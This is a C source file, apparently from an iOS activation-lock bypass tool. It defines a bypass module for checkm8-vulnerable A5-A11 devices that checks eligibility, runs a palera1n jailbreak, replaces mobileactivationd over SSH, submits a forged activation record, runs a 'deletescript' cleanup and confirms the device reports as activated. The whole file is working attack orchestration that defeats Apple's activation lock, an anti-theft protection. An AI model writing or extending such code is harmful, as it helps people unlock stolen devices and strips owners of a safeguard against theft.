/*
 * path_a.c -- A5-A11 bypass orchestration.
 *
 * Implements the bypass_module_t interface for checkm8-vulnerable devices.
 * Delegates exploit + jailbreak to palera1n, then runs the activation
 * bypass pipeline (mobileactivationd replacement, activation record
 * submission, deletescript cleanup).
 */

#include <stdlib.h>
#include <string.h>

#include "bypass/path_a.h"
#include "bypass/palera1n.h"
#include "bypass/deletescript.h"
#include "activation/activation.h"
#include "activation/record.h"
#include "util/log.h"

#include "bypass/path_a_internal.h"

/* ------------------------------------------------------------------ */
/* Module probe/execute                                                */
/* ------------------------------------------------------------------ */

static int
path_a_probe(device_info_t *dev)
{
    if (!dev) {
        log_error("path_a: probe called with NULL device");
        return -1;
    }

    if (dev->checkm8_vulnerable != 1) {
        log_info("path_a: device not checkm8-vulnerable (A12+ or unknown)");
        return 0;
    }

    if (dev->is_dfu_mode != 1) {
        log_info("path_a: device not in DFU mode");
        return 0;
    }

    log_info("path_a: device is eligible (checkm8-vulnerable, DFU mode)");
    return 1;
}

static int
path_a_activate(device_info_t *dev)
{
    plist_t record = NULL;
    char *xml = NULL;
    uint32_t xml_len = 0;
    int ret = -1;

    log_info("path_a: building activation record");
    record = record_build(dev);
    if (!record) {
        log_error("path_a: failed to build activation record");
        return -1;
    }

    xml = record_to_xml(record, &xml_len);
    if (!xml || xml_len == 0) {
        log_error("path_a: failed to serialize activation record to XML");
        record_free(record);
        return -1;
    }

    log_info("path_a: submitting activation record (%u bytes)", xml_len);
    ret = activation_submit_record(dev, xml, xml_len);
    if (ret != 0) {
        log_error("path_a: activation record submission failed");
    } else {
        log_info("path_a: activation record submitted successfully");
    }

    plist_mem_free(xml);
    record_free(record);
    return ret;
}

/*
 * path_a_execute -- Run the full A5-A11 bypass pipeline.
 *
 * Steps:
 *   1. palera1n jailbreak (checkm8 + PongoOS + rootful boot)
 *   2. Replace mobileactivationd via SSH
 *   3. Build and submit activation record
 *   4. Run deletescript cleanup
 *   5. Verify activation
 */
static int
path_a_execute(device_info_t *dev)
{
    int ret;

    if (!dev) {
        log_error("path_a: execute called with NULL device");
        return -1;
    }

    log_info("path_a: === Starting A5-A11 bypass for %s ===",
             dev->product_type);

    /* Step 1: palera1n jailbreak (replaces checkm8 + ramdisk + jbinit) */
    log_info("path_a: [1/5] Running palera1n jailbreak");
    ret = palera1n_jailbreak(dev);
    if (ret != 0) {
        log_error("path_a: palera1n jailbreak failed");
        return -1;
    }

    /* Step 2: Replace mobileactivationd via SSH */
    log_info("path_a: [2/5] Replacing mobileactivationd");
    ret = path_a_replace_mobileactivationd(dev);
    if (ret != 0) {
        log_error("path_a: mobileactivationd replacement failed");
        palera1n_stop_iproxy();
        return -1;
    }

    /* Step 3: Build and submit activation record */
    log_info("path_a: [3/5] Submitting activation record");
    ret = path_a_activate(dev);
    if (ret != 0) {
        log_error("path_a: activation failed");
        palera1n_stop_iproxy();
        return -1;
    }

    /* Step 4: Run deletescript cleanup */
    log_info("path_a: [4/5] Running deletescript cleanup");
    ret = deletescript_run(dev);
    if (ret != 0) {
        log_error("path_a: deletescript cleanup failed");
        palera1n_stop_iproxy();
        return -1;
    }

    /* Done with SSH tunnel */
    palera1n_stop_iproxy();

    /* Step 5: Verify activation state */
    log_info("path_a: [5/5] Verifying activation state");
    ret = activation_is_activated(dev);
    if (ret == 1) {
        log_info("path_a: === Bypass successful -- device is activated ===");
        return 0;
    } else if (ret == 0) {
        log_error("path_a: bypass completed but device is NOT activated");
        return -1;
    } else {
        log_error("path_a: failed to query activation state (ret=%d)", ret);
        return -1;
    }
}

/* ------------------------------------------------------------------ */
/* Module definition                                                   */
/* ------------------------------------------------------------------ */

const bypass_module_t path_a_module = {
    .name        = "path_a_palera1n",
    .description = "A5-A11 bypass via palera1n jailbreak + activation",
    .probe       = path_a_probe,
    .execute     = path_a_execute
};
